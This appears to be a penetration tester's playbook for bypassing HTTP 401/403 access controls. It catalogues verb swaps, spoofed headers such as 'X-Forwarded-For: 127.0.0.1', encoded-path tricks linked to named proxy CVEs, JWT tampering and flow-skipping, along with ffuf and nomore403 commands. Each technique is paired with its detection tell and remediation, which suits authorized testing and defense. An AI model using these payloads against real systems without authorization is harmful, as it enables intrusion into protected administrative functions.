# 403 / 401 & Authorization Bypass Playbook — `godmode-access-control`

Every technique is paired with the defense it defeats and the observable it leaves. The unifying mechanism: **the enforcing tier (WAF / reverse proxy / auth middleware) and the routing/parsing tier (app, upstream, framework) disagree** about the method, path, source, content-type, version, or role. Walk the tree, vary one dimension at a time, and record which disagreement produced the 200 — that is the remediation. Authorized scope only.

---

## 1. Method / verb matrix

| Defeats | Technique | Tell |
|---|---|---|
| guard that only matches `GET` (or a verb allow-list) | swap to `POST/PUT/PATCH/DELETE/HEAD/OPTIONS/TRACE` or an arbitrary verb | rare verb on a sensitive route |
| framework that routes `HEAD`→`GET` handler but guards only `GET` | `HEAD /admin` returns the protected status/headers | `HEAD` on admin paths |
| gateway with a verb→handler override map | `X-HTTP-Method-Override`, `X-Method-Override`, `X-HTTP-Method`, `_method=` | override header/param present |

## 2. Source-trust headers

| Defeats | Technique | Tell |
|---|---|---|
| "internal-only"/localhost allowlist read from a forwardable header | `X-Forwarded-For: 127.0.0.1`, `X-Real-IP`, `Client-IP`, `True-Client-IP`, `X-Originating-IP` | loopback IP in a client-supplied header |
| front-end path-rewrite trust | `X-Original-URL: /admin`, `X-Rewrite-URL: /admin` | rewrite headers from outside |
| host/vhost-based admin routing | `Host: localhost`, `X-Forwarded-Host`, `X-Host` | mismatched Host vs SNI |
| referer-based "came from admin" check | `Referer: https://target/admin` | referer spoof |

## 3. Path normalization / confusion (the proxy-CVE class)

| Defeats | Technique | Tell / CVE class |
|---|---|---|
| proxy ACL matching a literal path | `/admin/`, `/admin/.`, `/admin//`, `/./admin`, `/admin%20`, `/admin..;/`, `/admin.json`, case toggles | trailing/dot/encoded-space on protected route |
| front-end decodes once, app decodes twice | `%2e%2e`, `%252e%252e`, `%2f`, `%252f`, overlong `%c0%ae` | high decode-depth in URL |
| matcher that mishandles encoded restricted chars | `%2f %5c %00 %3b %3f %23` inside the path | **Traefik CVE-2025-66490** (`Path`/`PathPrefix`/`PathRegex`) |
| upstream `try_files` treating encoded `\` as separator | `/do%5ccuments/secret`, `/documents%5c..%5cadmin` | **Caddy GHSA-4xrr-hq4w-6vf4** |
| nginx `proxy_pass` decode+normalize differential | `/static../app/config`, missing trailing slash on the proxied location | **off-by-slash** source leak (Joshua Rogers) |
| matrix-param / semicolon smuggling | `/..;/admin`, `/admin;/`, `/public/..;/admin` | `;` segments in path |

## 4. Reverse-proxy header smuggling (forward-auth bypass)

| Defeats | Technique | CVE class |
|---|---|---|
| forward-auth that trusts an identity header the proxy *should* strip | send the trusted header yourself; abuse hop-by-hop stripping via `Connection: <header>` | **Fabio CVE-2025-48865** |
| header-name normalization gap (`_` vs `-`) | send `X_Forwarded_User` vs `X-Forwarded-User` — one tier normalizes, the other reads the raw | **OAuth2-proxy CVE-2025-64484**, Apache CVE-2022-31813 pattern |
| outpost/internal endpoints exempted from auth | reach an internal path the forward-auth integration doesn't protect | **Authentik GHSA-55mc-jpww-xm3p** |

Confirm scope before attacking proxy infrastructure; many of these touch shared gateways.

## 5. API version / surface downgrade

```text
/v2/admin -> /v1/ /v0/ /beta/ /internal/ /legacy/     (old route predates the authz fix)
REST locked -> GraphQL mutation equivalent (introspection lists admin ops)
web host -> mobile/partner API host or admin subdomain with weaker checks
HTTP/2 vs HTTP/1.1 ; http vhost vs https vhost (different routing/ACL table)
```

## 6. Content-type flip

```text
application/json <-> x-www-form-urlencoded <-> xml <-> multipart
```
Defeats: authz middleware parses one body format, the handler another; role/flow fields slip through the unparsed one.

## 7. Role / token tamper → function access

```text
JWT:  alg:none ; cracked-HMAC re-sign {"role":"admin"} ; RS256->HS256 confusion ; kid/jku/x5u injection
cookie: role=user->admin ; is_admin flip ; tenant/group id swap ; reversible-blob edit
GraphQL: call admin-only mutations directly; per-field authz often missing on nested resolvers
```
Test whether the *tampered role actually grants the function* — a forged token that the server rejects is not a finding; one it accepts for a privileged action is critical. Deep signing-key attacks belong in the auth skills.

## 8. Multi-step flow / state skip

```text
skip:   call step-3 endpoint directly (checkout/KYC/MFA-enroll/approval)
replay: feed a privileged intermediate token to a low-priv account
confirm:force-browse /success /finalize of a flow you shouldn't complete
flag:   flip step=done / kyc_verified=true / mfa_passed=true in body
race:   submit confirm before the deny commits (godmode-race-condition)
```

## 9. Automation

```bash
nomore403 -u https://target/admin            # 8 technique families, baselined
dontgo403 / 403jump / BypassFuzzer           # equivalents
ffuf -u https://target/admin -H "X-Forwarded-For: FUZZ" -w ips.txt -mc 200   # header fuzz
# Autorize: low-priv token = test identity, browse high-priv, review every "Bypassed!"
# AuthMatrix: roles x requests allow/deny grid (>2 roles)
```

---

## Detection note (for the report)
Each bypass leaves a precise tell: a loopback IP in a client header, high URL decode-depth, encoded separators (`%2f`/`%5c`/`%23`) on a protected route, rewrite/override headers from outside, unusual verbs on admin paths, role fields in request bodies, or out-of-order flow endpoints. The finding is **which tier disagreed with which** — name it (e.g. "Traefik `PathPrefix` matched `/app` but the backend routed `/app%2f..%2fadmin` to `/admin`"), because the remediation is to canonicalize *before* authorizing and to enforce the check at the application/data layer, not the proxy.
